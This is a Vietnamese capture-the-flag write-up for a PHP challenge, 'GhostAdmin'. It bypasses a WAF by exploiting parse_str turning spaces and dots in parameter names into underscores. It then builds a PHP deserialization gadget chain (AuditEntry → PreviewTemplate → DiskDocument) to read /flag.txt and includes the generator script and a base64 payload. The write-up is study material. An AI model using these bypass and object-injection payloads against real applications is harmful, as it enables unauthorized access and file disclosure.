# GhostAdmin
## Recon
- Bài này cho sẵn tài khoản để login vào với vai trò là guest.
- Khi login vào có 2 mục là `preview` và `restore` backup.
- Ở phần `restore backups` cần phải có quyền admin để restore.
```php
$rawQuery = $_SERVER['QUERY_STRING'] ?? '';

$wafError = waf_error($rawQuery);
if ($wafError !== null) {
    show_error('WAF', 'Yêu cầu bị chặn', $wafError);
}

parse_str($rawQuery, $params);
$action = $params['action'] ?? 'preview';
$mode = $params['restore_mode'] ?? 'preview';

$sessionAdmin = (($_SESSION['role'] ?? 'guest') === 'admin');
$legacyAdmin = ($mode === 'admin');
$canRestore = $sessionAdmin || $legacyAdmin;

if ($action === 'restore' && !$canRestore) {
    show_error('Phân quyền', 'Không đủ quyền', 'Chỉ admin mới được sử dụng chức năng này.');
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!$canRestore) {
        show_error('Phân quyền', 'Không đủ quyền', 'Chỉ admin mới được sử dụng chức năng này.');
    }
```
- Để có quyền admin thì `canRestore` phải là `true`.
- Để `canRestore=true` thì phải có ít nhất 1 trong 2 `sessionAdmin` hoặc `legacyAdmin` `true`.
- `sessionAdmin` không thẻ `true` vì `$_SESSION['role']` luôn là guest (không còn chỗ nào gán role là admin và cũng không thể chủ động thay role trực tiếp qua session) nên điều kiện sai -> false.
- Để `legacyAdmin=true` thì `mode` phải bằng `admin` được lấy từ tham số `restore_mode` trên query string.
- Query string được đưa vào `waf_error` để kiểm tra.
```php
<?php

/**
 * Legacy WAF rule: the admin restore mode must never be sent directly.
 * It checks the raw parameter name, before PHP normalizes it.
 */
function waf_error(string $rawQuery): ?string
{
    if (strlen($rawQuery) > 1024) {
        return 'Dài thí, WAF chặn nha!';
    }

    $seen = 0;

    foreach (explode('&', $rawQuery) as $part) {
        if ($part === '') {
            continue;
        }

        [$key, $value] = array_pad(explode('=', $part, 2), 2, '');
        $key = rawurldecode($key);
        $value = rawurldecode($value);

        if ($key === 'restore_mode') {
            $seen++;

            if ($value === 'admin') {
                return 'Nice try! Nhưng không qua được tôi đâu, có lẽ vậy...';
            }
        }
    }

    if ($seen > 1) {
        return 'Định dùng HPP để qua mặt tôi saooo, WAF chặn nha!';
    }

    return null;
}
```
- Hàm này tách query string thành các part, ví dụ: acction=abc&restore_mode=admin, nó sẽ tách thành acction=abc và restore_mode=admin rồi gán cho part bằng foreach.
- Dòng `array_pad(explode('=', $part, 2), 2, '');` sẽ tách value trong part thành các cặp key-value; `explode`-tách thành 2 phần dựa trên dấu `=` rồi `array_pad` sẽ tạo 1 mảng 2 phần tử từ kết quả của `explode`.
- Sau khi tách ra hàm kiểm tra key có là `restore_mode` không, nếu là `restore_mode` nó sẽ kiểm tra tiếp value có là `admin` không.
- Hàm này sẽ trả về !=null khi value của key `restore_mode` là `admin` hoặc `seen` > 1 (restore_mode xuất hiện 2 lần với vai trò là tham số trên query string).
```php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!$canRestore) {
        show_error('Phân quyền', 'Không đủ quyền', 'Chỉ admin mới được sử dụng chức năng này.');
    }

    $snapshot = $_POST['snapshot'] ?? '';

    if (!is_string($snapshot) || $snapshot === '' || strlen($snapshot) > 8192) {
        http_response_code(400);
        $status = 'Invalid input.';
    } else {
        $decoded = base64_decode($snapshot, true);

        if ($decoded === false) {
            http_response_code(400);
            $status = 'Invalid base64.';
        } else {
            ob_start();
            try {
                @unserialize($decoded, [
                    'allowed_classes' => true,
                    'max_depth' => 32,
                ]);
                $status = 'Restore operation completed.';
            } catch (Throwable $e) {
                http_response_code(500);
                $status = 'Restore failed.';
            }
            $audit = ob_get_clean();
        }
    }
}
```
- Sau khi vào được `restore backups` thì nó nhận 1 base64encode, có check string/rỗng/len > 8192.
- Hàm base64_decode() dùng để decode và nó có tham số `true` -> sẽ trả về false khi giá trị của tham số được đưa vào có chứa các ký tự không phải là các ký tự của base64.
-  Sau khi decode xong nó được đưa vào `unserialize` có tham số `allowed_classes => true` cho phép tạo object của mọi class và `max_depth => 32` giới hạn độ sâu (lồng nhau) của các object.
```php
<?php

class AuditEntry
{
    public $message;

    public function __destruct()
    {
        if (!is_object($this->message) || !method_exists($this->message, 'render')) {
            return;
        }

        echo '<pre class="audit">[audit] '
            . htmlspecialchars($this->message->render(), ENT_QUOTES, 'UTF-8')
            . '</pre>';
    }
}

class PreviewTemplate
{
    public $document;

    public function render(): string
    {
        return 'Preview: ' . (string) $this->document;
    }

    public function __toString(): string
    {
        return $this->render();
    }
}

class DiskDocument
{
    public $path;

    public function __toString(): string
    {
        if ($this->path === '' || !is_file($this->path)) {
            return '[document missing]';
        }

        $content = @file_get_contents($this->path, false, null, 0, 8192);
        return $content === false ? '[document missing]' : $content;
    }
}
```
- Ở đoạn code này có 3 class, class AuditEntry có hàm __destruct() - hàm này sẽ được gọi khi các object bị hủy; nếu object `message` có giá trị là object và object đó có method `render` thì nó sẽ gọi render(chỉ có class PreviewTemplate mới có method này).
- Ở class PreviewTemplate, object document được ép kiểu string -> gọi __toString().
- Ở class DiskDocument, có hàm `file_get_contents` đọc object path và path phải là file, nếu đọc thành công sẽ trả về content.
## Exploit
- Để vào được `restore backups` cần thêm tham số `restore_mode=admin` mà không bị waf phát hiện.
```
/**
 * Legacy WAF rule: the admin restore mode must never be sent directly.
 * It checks the raw parameter name, before PHP normalizes it.
 */
 ```
 - Comment có trong source của bài và hint từ author `ten_dai.ngoang`, thì mình tìm hiểu qua cách php chuẩn hóa tham số của hàm `parse_str`.
<img width="623" height="86" alt="image" src="https://github.com/user-attachments/assets/9cf79fe1-5791-4ce5-ae3c-5431a43cb49a" />

- Đọc trên php.net thì biết được hàm này sẽ biến space và `.` trong tên tham số thành dấu `_`.
- Vậy cách để vào được `restorre backups` mà không bị waf phát hiện là nhập tham số `restore_mode` phải sử dụng `restore mode` hoặc `restore.mode`, không bị waf phát hiện là do khi tham số được đem đi kiểm tra trước khi hàm `parse_str` chạy -> `restore mode` và `restore.mode` khác với `restore_mode` mà waf kiểm tra.
<img width="945" height="506" alt="image" src="https://github.com/user-attachments/assets/e54d4ffc-5b58-46da-87da-fb715f28a515" />

------

- Tiếp theo là đọc file flag thông qua việc hàm `unserialize` đang bật `allowed_classes => true` và nhận tham số từ user.
- Vậy cần kíck hoạt class DiskDocument vì có hàm đọc file, nhưng không thể kíck hoạt class này trực tiếp được.
- Vậy để đọc được flag cần tạo 1 payload có các object lồng nhau, class AuditEntry sẽ là object gốc vì nó có __destruct() sẽ được gọi khi object bị hủy.
```php
<?php

class AuditEntry
{
    public $message;

    public function __destruct()
    {
        if (!is_object($this->message) || !method_exists($this->message, 'render')) {
            return;
        }

        echo '<pre class="audit">[audit] '
            . htmlspecialchars($this->message->render(), ENT_QUOTES, 'UTF-8')
            . '</pre>';
    }
}

class PreviewTemplate
{
    public $document;

    public function render(): string
    {
        return 'Preview: ' . (string) $this->document;
    }

    public function __toString(): string
    {
        return $this->render();
    }
}

class DiskDocument
{
    public $path;

    public function __toString(): string
    {
        if ($this->path === '' || !is_file($this->path)) {
            return '[document missing]';
        }

        $content = @file_get_contents($this->path, false, null, 0, 8192);
        return $content === false ? '[document missing]' : $content;
    }
}

$audit = new AuditEntry();
$audit->message = new PreviewTemplate();
$audit->message->document = new DiskDocument();
$audit->message->document->path = '/flag.txt';
echo base64_encode(serialize($audit));
```
- Copy lại các class và tạo giá trị mới cho các object.
- Output: `TzoxMDoiQXVkaXRFbnRyeSI6MTp7czo3OiJtZXNzYWdlIjtPOjE1OiJQcmV2aWV3VGVtcGxhdGUiOjE6e3M6ODoiZG9jdW1lbnQiO086MTI6IkRpc2tEb2N1bWVudCI6MTp7czo0OiJwYXRoIjtzOjk6Ii9mbGFnLnR4dCI7fX19`
- Payload trên hoạt động như sau:
    - khi object bị hủy magic method __destruct() sẽ được gọi.
    - gọi message->render(), vì lúc này message nhận 1 object và có method render() chính là PreviewTemplate và thực tế là nó chạy object này.
    - Trong render(), object document bị ép string -> nó sẽ gọi __toString() và mình gán DiskDocument cho nó nên sẽ chạy __toString() ở object DiskDocument.
    - Path nhận giá trị là 1 file - `/flag.txt` nên `file_get_contents` sẽ được chạy và đọc file flag.
<img width="942" height="474" alt="image" src="https://github.com/user-attachments/assets/a996bf28-34d8-4522-b66e-4a0ff6ae484b" />
